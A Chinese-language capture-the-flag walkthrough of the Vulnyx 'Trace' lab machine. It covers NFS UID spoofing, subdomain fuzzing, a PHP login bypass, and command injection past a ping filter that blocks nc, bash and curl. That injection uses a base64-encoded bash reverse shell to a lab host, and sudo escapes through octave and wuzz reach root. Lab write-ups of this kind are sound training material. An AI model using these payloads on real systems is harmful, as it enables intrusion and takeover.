---
date: 2025-02-07T00:02:38+08:00
title : 'Vulnyx-Trace'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.1.12 -p 22,80,111,2049,42865,44049,56229,59547 -o nmapscan/nmap_tcp
PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp    open  http     Apache httpd 2.4.56 ((Debian))
|_http-server-header: Apache/2.4.56 (Debian)
|_http-title: Apache2 Debian Default Page: It works
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3           2049/udp   nfs
|   100003  3           2049/udp6  nfs
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      36169/tcp6  mountd
|   100005  1,2,3      49279/udp   mountd
|   100005  1,2,3      58308/udp6  mountd
|   100005  1,2,3      59547/tcp   mountd
|   100021  1,3,4      33473/udp6  nlockmgr
|   100021  1,3,4      42865/tcp   nlockmgr
|   100021  1,3,4      44431/tcp6  nlockmgr
|   100021  1,3,4      44852/udp   nlockmgr
|   100227  3           2049/tcp   nfs_acl
|   100227  3           2049/tcp6  nfs_acl
|   100227  3           2049/udp   nfs_acl
|_  100227  3           2049/udp6  nfs_acl
2049/tcp  open  nfs      3-4 (RPC #100003)
42865/tcp open  nlockmgr 1-4 (RPC #100021)
44049/tcp open  mountd   1-3 (RPC #100005)
56229/tcp open  mountd   1-3 (RPC #100005)
59547/tcp open  mountd   1-3 (RPC #100005)
MAC Address: 08:00:27:1D:25:B8 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
```

NFS就是Network File System的缩写，它最大的功能就是可以通过网络，让不同的机器、不同的操作系统可以共享彼此的文件。

NFS服务器可以让PC将网络中的NFS服务器共享的目录挂载到本地端的文件系统中，而在本地端的系统中来看，那个远程主机的目录就好像是自己的一个磁盘分区一样，在使用上相当便利。

```text
$ showmount -e 192.168.1.12
Export list for 192.168.1.12:
/var/www/html *

$ sudo mount -t nfs 192.168.1.12:/var/www/html /mnt

$ ls -la
```

ls: 7828d2f51ceb3aefbd12aa383ec9d5e9: 权限不够

ls: index.html: 权限不够

总计 24

drwxrwxrwx  3 www-data www-data  4096 2023年 6月13日 .

drwxr-xr-x 19 root     root      4096  1月12日 07:39 ..

drwx------  2 www-data www-data  4096 2023年 6月13日 7828d2f51ceb3aefbd12aa383ec9d5e9

-rw-------  1 www-data www-data 10701 2023年 6月12日 index.html

NFS 只看 UID，不看用户

所以我们本地修改 www-data 的 /etc/passwd 的配置

```text
www-data:x:33:33:www-data:/var/www:/bin/bash
```

登录进 www-data 的用户进行读取

```text
www-data@kali:/mnt/7828d2f51ceb3aefbd12aa383ec9d5e9$ cat index.html
<h2>Hi</h2>

<script>
    window.location.href = "http://staffserve.nyx";
</script>

$ sudo umount /mnt
$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.12    staffserve.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

$ wfuzz -c --hh 10701 -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://staffserve.nyx/ -H "Host:FUZZ.staffserve.nyx"
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000002417:   200        20 L     36 W       434 Ch      "admin3"
000009532:   400        10 L     35 W       301 Ch      "#www"
000010581:   400        10 L     35 W       301 Ch      "#mail"

$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.12    staffserve.nyx admin3.staffserve.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

检查 PHP 比较错误： user[]=a&pwd=b , user=a&pwd[]=b , user[]=a&pwd[]=b

```text
$ curl -X POST 'http://admin3.staffserve.nyx/random.php' --data 'login=admin&password[]=123'
...
<p>For network tests you can use the domain: <strong>networkteste.nyx</strong></p>
...

$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.12    staffserve.nyx admin3.staffserve.nyx networkteste.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

$ wfuzz -c --hh 10701 -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://networkteste.nyx/ -H "Host:FUZZ.networkteste.nyx"
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000001189:   200        7 L      22 W       200 Ch      "ping"
000009532:   400        10 L     35 W       301 Ch      "#www"
000010581:   400        10 L     35 W       301 Ch      "#mail"

$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
192.168.1.12    staffserve.nyx admin3.staffserve.nyx networkteste.nyx ping.networkteste.nyx

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

访问 ping.networkteste.nyx

```text
$ rev tmp
<h4>Check connectivity of an IP:</h4>
<form method="post" action="">
<input type="text" placeholder=" Enter IP for PING" name="pinger">
<br>
<input type="submit" name="submitt" value="Ping">
</form>

<?php
   if (isset($_POST['submitt']))
{
        $word=array(";","bin","&"," &&","ls","nc","dir","pwd","mv","rm","socat","awk","gawk","telnet","sh","bash","exec","cat","more","curl","wget","python","python2","python2.7","python3","python3.9","chmod","perl","ruby","ncat","php");
        $pinged=$_POST['pinger'];
        $newStr = str_replace($word, "", $pinged);
        if(strcmp($pinged, $newStr) == 0)
                {
                   $flag=1;
                }
       else
                {
                  $flag=0;
                  echo '<span style="color: red;"/span>';
                }
}

if ($flag==1){
$outer=shell_exec("/usr/bin/ping -c 1 $pinged");
echo "<pre/pre>";
}
?>
```

可以看到没有过滤 echo、base64、''、|

我们构造 payload

```text
$ echo 'bash -c "bash -i >& /dev/tcp/192.168.1.32/1234 0>&1"' | base64
YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuMzIvMTIzNCAwPiYxIgo=

|| echo 'YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuMzIvMTIzNCAwPiYxIgo=' | base64 -d | s''h


$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.12] 53292
bash: cannot set terminal process group (492): Inappropriate ioctl for device
bash: no job control in this shell
www-data@trace:/var/www/site2$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@trace:/var/www/site1$ cat index.php
...
<?php
  if(!strcmp($_POST['login'], "admin") && !strcmp($_POST['password'], "m3g4S3cuR3p4zzW0rd"))
  {
?>
...

www-data@trace:/var/www/site1$ su yan
Password:m3g4S3cuR3p4zzW0rd
yan@trace:/var/www/site1$ id
uid=1000(yan) gid=1000(yan) grupos=1000(yan)

yan@trace:~$ cat user.txt
3c634be72443947fbab304de01913091

yan@trace:~$ sudo -l
Matching Defaults entries for yan on trace:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User yan may run the following commands on trace:
    (nel) NOPASSWD: /usr/bin/octave

yan@trace:~$ sudo -u nel octave --eval 'system("/bin/sh")'
octave: X11 DISPLAY environment variable not set
octave: disabling GUI features
$ bash
nel@trace:/home/yan$ id
uid=1001(nel) gid=1001(nel) grupos=1001(nel)

nel@trace:~$ sudo -l
Matching Defaults entries for nel on trace:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User nel may run the following commands on trace:
    (root) NOPASSWD: /usr/bin/wuzz
```

在这之前需要使用生成 SSH 密钥对用 SSH 登录

如果是

```text
nel@trace:~$ wuzz
Error! Too small screen
```

把 terminal 拉大一点就好了

```text
nel@trace:~$ sudo wuzz
<F1>
先 <ESC> 退出当前页面之后按 <CTRL> + <O>
```

进入编辑，发现是  vim 的页面

按 :!bash 回车

```text
root@trace:~# id
uid=0(root) gid=0(root) grupos=0(root)

root@trace:~# cat root.txt
f5385b0998fbf815619dc5c73767ceef
```
